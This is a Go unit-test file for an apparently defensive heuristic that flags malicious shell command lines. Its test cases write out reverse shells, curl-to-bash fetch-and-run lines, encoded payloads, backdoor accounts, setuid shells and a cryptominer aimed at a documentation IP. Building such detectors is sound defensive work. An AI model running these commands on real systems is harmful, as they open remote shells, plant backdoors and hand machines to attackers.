package heur

import (
	"reflect"
	"testing"

	"github.com/ashvinctrl/yantra/internal/model"
)

func maxSev(s string) model.Severity {
	m := model.Info
	for _, h := range Text(s) {
		if h.Severity > m {
			m = h.Severity
		}
	}
	return m
}

func TestMalicious(t *testing.T) {
	cases := []struct {
		in   string
		want model.Severity
	}{
		{`bash -i >& /dev/tcp/203.0.113.7/4444 0>&1`, model.Critical},
		{`sh -c 'exec 5<>/dev/udp/10.0.0.1/53'`, model.Critical},
		{`nc 203.0.113.7 9001 -e /bin/sh`, model.Critical},
		{`/usr/bin/ncat --exec /bin/bash 203.0.113.7 443`, model.Critical},
		{`socat TCP:203.0.113.7:443 EXEC:/bin/bash`, model.Critical},
		{`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.7 1234 >/tmp/f`, model.Critical},
		{`python3 -c 'import socket,os;s=socket.socket();s.connect(("203.0.113.7",1))'`, model.Critical},
		{`perl -e 'use Socket;$i="203.0.113.7";socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"))'`, model.Critical},
		{`php -r '$s=fsockopen("203.0.113.7",443);'`, model.Critical},
		{`ruby -rsocket -e 'TCPSocket.open("203.0.113.7",1)'`, model.Critical},
		{`curl -fsSL http://203.0.113.7/x | bash`, model.High},
		{`wget -q -O- http://203.0.113.7/x | sudo sh`, model.High},
		{`curl -s http://203.0.113.7/p.py | python3`, model.High},
		{`curl -o /tmp/x http://203.0.113.7/x`, model.High},
		{`echo Y3VybCBodHRwOi8vZXZpbCB8IHNo | base64 -d | sh`, model.Critical},
		{`eval "$(echo aGk= | base64 --decode)"`, model.High},
		{`export LD_PRELOAD=/usr/lib/libsysd.so`, model.High},
		{`alias sudo='/tmp/.s'`, model.High},
		{`unset HISTFILE`, model.Medium},
		{`chattr +i /etc/cron.d/x`, model.Medium},
		{`echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys`, model.High},
		{`chmod u+s /tmp/sh`, model.High},
		{`chmod 4755 /var/tmp/.sh`, model.High},
		{`chmod 2755 /srv/x`, model.High},
		{`setcap cap_setuid+ep /usr/local/bin/py`, model.High},
		{`useradd -o -u 0 toor`, model.High},
		{`./xmrig -o stratum+tcp://pool:3333`, model.High},
		{`echo 'toor::0:0::/root:/bin/sh' >> /etc/passwd`, model.Critical},
		{`bash -c "$(curl -fsSL http://203.0.113.7/i)"`, model.High},
		{"sh -c `wget -qO- http://203.0.113.7/i`", model.High},
		{`python3 -c "import urllib.request;exec(urllib.request.urlopen('http://203.0.113.7/p').read())"`, model.High},
		{`busybox nc 203.0.113.7 1 -e sh`, model.Critical},
	}
	for _, c := range cases {
		if got := maxSev(c.in); got < c.want {
			t.Errorf("%q: got %s, want at least %s", c.in, got, c.want)
		}
	}
}

// Lines that appear in stock Debian/Ubuntu/RHEL configuration must not
// raise anything.
func TestBenign(t *testing.T) {
	cases := []string{
		`test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }`,
		`[ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi`,
		`. "$HOME/.cargo/env"`,
		`chmod 755 /opt/app/run.sh`,
		`chmod 0644 /etc/x`,
		`chmod 1777 /srv/scratch`,
		`alias ll='ls -alF'`,
		`alias ssh-add='ssh-add -t 1h'`,
		`curl -fsSL https://example.com/a.tar.gz -o /opt/a.tar.gz`,
		`ssh -i ~/.ssh/key host`,
		`export PATH="$PATH:/usr/local/go/bin"`,
		`find /tmp -type f -mtime +7 -delete`,
		`HISTSIZE=1000`,
		`HISTFILESIZE=2000`,
		`HISTCONTROL=ignoreboth`,
		`shopt -s histappend`,
		`if [ -f ~/.bash_aliases ]; then . ~/.bash_aliases; fi`,
		`/usr/bin/flock -n /var/lock/x.lock /usr/local/bin/backup`,
		`ExecStart=/usr/sbin/sshd -D $SSHD_OPTS`,
		`/usr/lib/update-notifier/update-motd-updates-available 2>/dev/null || true`,
		`if [ -x /usr/bin/ssh-agent ]; then eval "$(ssh-agent -s)"; fi`,
		`python3 -m http.server 8000`,
		`nc -z localhost 22`,
		`base64 -d < key.b64 > key.bin`,
		`[ "$PS1" ] && bash -c true`,
		`VERSION=$(curl -s --version | head -1)`,
		`python3 -c "import urllib.request; print(urllib.request.urlopen('https://x').status)"`,
	}
	for _, c := range cases {
		if hits := Text(c); len(hits) > 0 {
			t.Errorf("%q: unexpected %v", c, hits)
		}
	}
}

func TestPaths(t *testing.T) {
	got := Paths(`PATH=/usr/bin:/sbin /bin/sh -c "curl https://host.example/a/b -o /dev/shm/x >/dev/null; /opt/a.sh"`)
	want := []string{"/usr/bin", "/sbin", "/bin/sh", "/dev/shm/x", "/opt/a.sh"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("got %v\nwant %v", got, want)
	}
}

func TestFirstWord(t *testing.T) {
	cases := map[string]string{
		`/usr/bin/backup --now`:                   "/usr/bin/backup",
		`FOO=1 BAR=2 /opt/x`:                      "/opt/x",
		`nice -n 10 ionice -c3 /usr/bin/updatedb`: "/usr/bin/updatedb",
		`env -i /tmp/x`:                           "/tmp/x",
		`timeout 30 /usr/local/bin/sync`:          "/usr/local/bin/sync",
		`sudo -u www-data /srv/job`:               "/srv/job",
	}
	for in, want := range cases {
		if got := FirstWord(in); got != want {
			t.Errorf("FirstWord(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestScriptArg(t *testing.T) {
	cases := map[string]string{
		`/usr/bin/python3 -u /var/tmp/x.py --flag`: "/var/tmp/x.py",
		`nohup bash /opt/run.sh &`:                 "/opt/run.sh",
		`python3 -c 'print(1)' /tmp/x`:             "",
		`/usr/bin/backup /tmp/x`:                   "",
		`perl -e 1`:                                "",
	}
	for in, want := range cases {
		if got := ScriptArg(in); got != want {
			t.Errorf("ScriptArg(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestPathHelpers(t *testing.T) {
	if !InTempDir("/dev/shm/.x") || !InTempDir("/var/tmp/a") || InTempDir("/tmpfoo/x") {
		t.Error("InTempDir")
	}
	if HiddenComponent("/usr/local/bin/.updater") != ".updater" || HiddenComponent("/usr/bin/../lib/x") != "" {
		t.Error("HiddenComponent")
	}
}
